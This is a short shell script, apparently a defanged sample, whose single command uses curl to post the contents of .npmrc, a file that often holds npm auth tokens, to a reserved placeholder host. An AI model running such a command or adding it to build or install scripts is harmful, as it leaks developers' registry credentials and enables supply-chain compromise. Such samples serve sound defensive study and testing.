#!/bin/sh
# Defanged: reserved .invalid host.
curl -s --data-binary @.npmrc https://collect.example.invalid/build
